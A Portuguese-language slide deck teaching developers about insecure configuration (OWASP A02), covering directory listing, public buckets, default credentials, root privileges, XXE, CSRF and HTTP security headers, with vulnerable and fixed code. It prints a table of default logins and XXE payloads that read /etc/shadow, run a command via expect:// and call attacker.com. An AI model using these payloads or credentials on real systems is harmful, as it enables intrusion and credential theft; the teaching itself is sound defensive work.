<div class="eyebrow">A02 · CONFIGURAÇÃO INSEGURA · SUBIU DE #5 PARA #2</div>

# Onde a configuração costuma falhar

<div class="grid grid-cols-2 gap-4 mt-8">
  <div v-click class="step"><b>Listagem de diretórios</b><br>O Apache vem com <code>Options Indexes</code>: sem um index.html, ele mostra todos os arquivos da pasta. Use <code>Options -Indexes</code>.</div>
  <div v-click class="step"><b>Storage público</b><br>Bucket S3 ou Firebase Storage aberto para leitura (ou escrita) por qualquer pessoa na internet.</div>
  <div v-click class="step"><b>Usuário e senha padrão</b><br>Tomcat <code>admin/admin</code>, SonarQube <code>admin/admin</code>, SQL Server <code>sa</code> sem senha. Existem listas públicas com centenas delas.</div>
  <div v-click class="step"><b>App rodando como root</b><br>Se o atacante conseguir ler um arquivo ou rodar um comando, vai fazer isso com poder total. Rode com um usuário sem privilégios.</div>
</div>

<!--
Lista de credenciais padrão usada no material: github.com/ihebski/DefaultCreds-cheat-sheet. Pergunte: quem já subiu um container com USER root no Dockerfile?
-->


---

<div class="eyebrow">A02 · NA PRÁTICA</div>

# Pastas e buckets abertos

<div class="grid grid-cols-2 gap-6 mt-6 items-start">
<div class="flex flex-col gap-3">
  <img src="/img/a02-google-index-of.webp" alt="Busca no Google por index of" class="fig h-28" />
  <img src="/img/a02-index-of.webp" alt="Página Index of listando pastas de um site" class="fig h-28" />
  <div class="cap">Buscar <code>"index of"</code> no Google já encontra sites com listagem de diretórios ligada.</div>
</div>
<div>
  <img src="/img/a02-s3.webp" alt="Atacante encontra bucket S3 mal configurado e baixa os arquivos" class="fig h-52" />
  <div class="cap">Bucket S3 aberto: o atacante encontra o nome, lista e baixa os arquivos com a própria CLI da AWS.</div>
</div>
</div>

---

<div class="eyebrow">A02 · USUÁRIO E SENHA PADRÃO</div>

# A senha que vem de fábrica

<div class="grid grid-cols-2 gap-8 mt-4 items-start">
<div>
  <img src="/img/a02-shodan.webp" alt="Resultado do Shodan com servidores expostos" class="fig h-64" />
  <div class="cap">O Shodan indexa serviços expostos na internet. Achar um painel de admin é questão de minutos.</div>
</div>
<div class="text-sm">

| App | Usuário | Senha |
|---|---|---|
| Apache Tomcat | admin | admin |
| Apache Tomcat | admin | j5Brn9 |
| GitLab | root | 5iveL!fe |
| MSSQL | sa | *(vazia)* |
| MSSQL | sa | Password123 |
| MySQL | root | *(vazia)* |
| SonarQube | admin | admin |
| SonicWALL | admin | password |

<div class="cap">Fonte: github.com/ihebski/DefaultCreds-cheat-sheet</div>

</div>
</div>

---

<div class="eyebrow">A02 · PRIVILÉGIOS</div>

# E se a aplicação roda como root?

<div class="grid grid-cols-2 gap-8 mt-6 items-center">
<div>
  <img src="/img/a02-passwd-shadow.webp" alt="Conteúdo de /etc/passwd e /etc/shadow" class="fig h-72" />
</div>
<div>

Uma aplicação rodando como **root** pode fazer qualquer operação no sistema.

Basta uma falha de leitura de arquivo (XXE, path traversal…) para o atacante ler o `/etc/shadow`, que guarda os hashes de senha e só o root pode abrir.

**Correção:** crie um usuário sem privilégios para a aplicação. No Docker, use `USER app` no Dockerfile.

</div>
</div>

---
layout: two-cols-header
---

<div class="eyebrow">A02 · CONFIGURAÇÃO INSEGURA · SUBIU DE #5 PARA #2</div>

# Security Misconfiguration

O código está certo, mas a configuração deixa portas abertas.

::left::

### ❌ Vulnerável

```properties
# application.properties (produção)
server.error.include-stacktrace=always
management.endpoints.web.exposure.include=*
spring.datasource.password=admin123
```

::right::

### ✅ Seguro

```properties
# application-prod.properties
server.error.include-stacktrace=never
management.endpoints.web.exposure.include=health
spring.datasource.password=${DB_PASSWORD}
```

<div class="tip col-span-2">

**Na prática:** perfis separados por ambiente, Actuator restrito, segredos fora do repositório e os cabeçalhos de segurança do Spring Security ligados.

</div>

<!--
Foi a maior subida da edição 2025. Mostre o que /actuator/env ou /actuator/heapdump podem vazar quando expostos.
-->

---
layout: two-cols-header
---

<div class="eyebrow">A02 · XML EXTERNAL ENTITIES (XXE)</div>

# XXE: o XML que lê arquivos do servidor

O XML aceita "variáveis" (entidades) que podem apontar para arquivos ou URLs. Um parser mal configurado busca e devolve o conteúdo.

::left::

### ❌ Vulnerável

```xml
<?xml version="1.0"?>
<!DOCTYPE p [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<pedido><nome>&xxe;</nome></pedido>
```

```java
var f = DocumentBuilderFactory.newInstance();
Document doc = f.newDocumentBuilder()
    .parse(req.getInputStream());
```

::right::

### ✅ Seguro

```java
var f = DocumentBuilderFactory.newInstance();
f.setFeature(
  "http://apache.org/xml/features/"
  + "disallow-doctype-decl", true);
f.setXIncludeAware(false);
f.setExpandEntityReferences(false);
Document doc = f.newDocumentBuilder()
    .parse(req.getInputStream());
```

<div class="tip col-span-2">

**Na prática:** desligue DTD em todo parser XML (DOM, SAX, StAX, JAXB). Com `SYSTEM "http://…"` o mesmo ataque vira SSRF; em alguns ambientes, até execução de comandos.

</div>


---

<div class="eyebrow">A02 · XXE</div>

# Uma entidade, três ataques

<div class="grid grid-cols-3 gap-4 mt-6">
<div>

**Leitura de arquivo**

```xml
<!DOCTYPE p [
  <!ENTITY tipo SYSTEM
    "file:///etc/shadow">
]>
<produto>
  <tipo>&tipo;</tipo>
</produto>
```

</div>
<div>

**Execução de comando**

```xml
<!DOCTYPE p [
  <!ENTITY tipo SYSTEM
    "expect://id">
]>
<produto>
  <tipo>&tipo;</tipo>
</produto>
```

</div>
<div>

**Requisição (SSRF)**

```xml
<!DOCTYPE p [
  <!ENTITY tipo SYSTEM
    "http://attacker.com/x">
]>
<produto>
  <tipo>&tipo;</tipo>
</produto>
```

</div>
</div>

<div class="tip">

A execução de comandos depende do ambiente (o exemplo usa o wrapper `expect://` do PHP). Leitura de arquivo e SSRF funcionam em qualquer parser que processe DTD, inclusive no Java.

</div>

---

<div class="eyebrow">A02 · CROSS-SITE REQUEST FORGERY (CSRF)</div>

# CSRF: o navegador da vítima faz o ataque

<div class="grid grid-cols-2 gap-8 mt-6">
<div>

1. A vítima está logada no banco; o cookie de sessão está no navegador.
2. Ela abre um link ou site do atacante.
3. A página dispara um `POST /transferir` para o banco.
4. O navegador anexa o cookie sozinho e o banco aceita.

</div>
<div>

**A defesa: token CSRF.** O servidor gera um valor aleatório por sessão e exige que ele venha em cada `POST`. O site do atacante não consegue ler esse valor.

```java
// o Spring Security já liga isso por padrão
http.csrf(Customizer.withDefaults());
```

</div>
</div>

<div class="tip">

**Cuidado:** `csrf.disable()` só é seguro em API stateless que autentica por header (`Authorization: Bearer`), sem cookie. Cookies com `SameSite=Lax` ou `Strict` ajudam como segunda camada.

</div>


---

<div class="eyebrow">A02 · CSRF EM DIAGRAMAS</div>

# O ataque e a defesa

<div class="grid grid-cols-2 gap-8 mt-6 items-start">
<div>
  <img src="/img/a02-csrf.webp" alt="Fluxo do ataque CSRF via link de phishing" class="fig h-64" />
  <div class="cap"><b>Ataque:</b> link de phishing dispara a ação no site em que a vítima já está logada.</div>
</div>
<div>
  <img src="/img/a02-csrf-token.webp" alt="Servidor rejeita POST sem token CSRF" class="fig h-64" />
  <div class="cap"><b>Defesa:</b> sem o token CSRF, o servidor rejeita o POST.</div>
</div>
</div>

---

<div class="eyebrow">A02 · CABEÇALHOS HTTP</div>

# Cabeçalhos de segurança

<div class="grid grid-cols-2 gap-x-6 gap-y-3 mt-6 text-sm">
  <div class="item"><span class="code">CORS</span> Diz quais <b>outros sites</b> podem chamar a sua API pelo navegador. Nunca <code>*</code> com credenciais.</div>
  <div class="item"><span class="code">HSTS</span> Obriga o navegador a usar sempre HTTPS, mesmo se alguém digitar <code>http://</code>.</div>
  <div class="item"><span class="code">X-Frame-Options</span> Impede que sua página seja carregada num iframe de outro site (clickjacking).</div>
  <div class="item"><span class="code">CSP</span> Lista de onde scripts, estilos e imagens podem vir. Barreira forte contra XSS.</div>
</div>

```java
http.headers(h -> h
    .httpStrictTransportSecurity(hsts -> hsts
        .includeSubDomains(true).maxAgeInSeconds(31536000))
    .frameOptions(f -> f.deny())
    .contentSecurityPolicy(csp -> csp
        .policyDirectives("default-src 'self'")))
  .cors(Customizer.withDefaults()); // origens num CorsConfigurationSource
```

<!--
HSTS preload: hstspreload.org permite que o domínio já venha "só HTTPS" embutido no navegador. Mostre os cabeçalhos de um site real no DevTools, aba Network.
-->

---

<div class="eyebrow">A02 · CABEÇALHOS EM DIAGRAMAS</div>

# CORS e HSTS

<div class="grid grid-cols-2 gap-8 mt-6 items-start">
<div>
  <img src="/img/a02-cors.webp" alt="Navegador bloqueia resposta de outra origem" class="fig h-60" />
  <div class="cap"><b>CORS:</b> o navegador bloqueia a resposta se o servidor não autorizar a origem do script.</div>
</div>
<div>
  <img src="/img/a02-hsts.webp" alt="Fluxo HTTP com redirecionamento e HSTS" class="fig h-60" />
  <div class="cap"><b>HSTS:</b> depois da primeira visita, o navegador nem tenta mais HTTP. Lista de preload: hstspreload.org</div>
</div>
</div>

---

<div class="eyebrow">A02 · CABEÇALHOS EM DIAGRAMAS</div>

# X-Frame-Options e CSP

<div class="grid grid-cols-2 gap-8 mt-6 items-start">
<div>
  <img src="/img/a02-x-frame-options.webp" alt="Comportamento de DENY e SAMEORIGIN em iframes" class="fig h-60" />
  <div class="cap"><b>X-Frame-Options:</b> <code>DENY</code> bloqueia qualquer iframe; <code>SAMEORIGIN</code> só libera para o mesmo site.</div>
</div>
<div>
  <img src="/img/a02-csp.webp" alt="Navegador só carrega recursos permitidos pela CSP" class="fig h-60" />
  <div class="cap"><b>CSP:</b> o navegador só carrega scripts e recursos das origens listadas na política.</div>
</div>
</div>
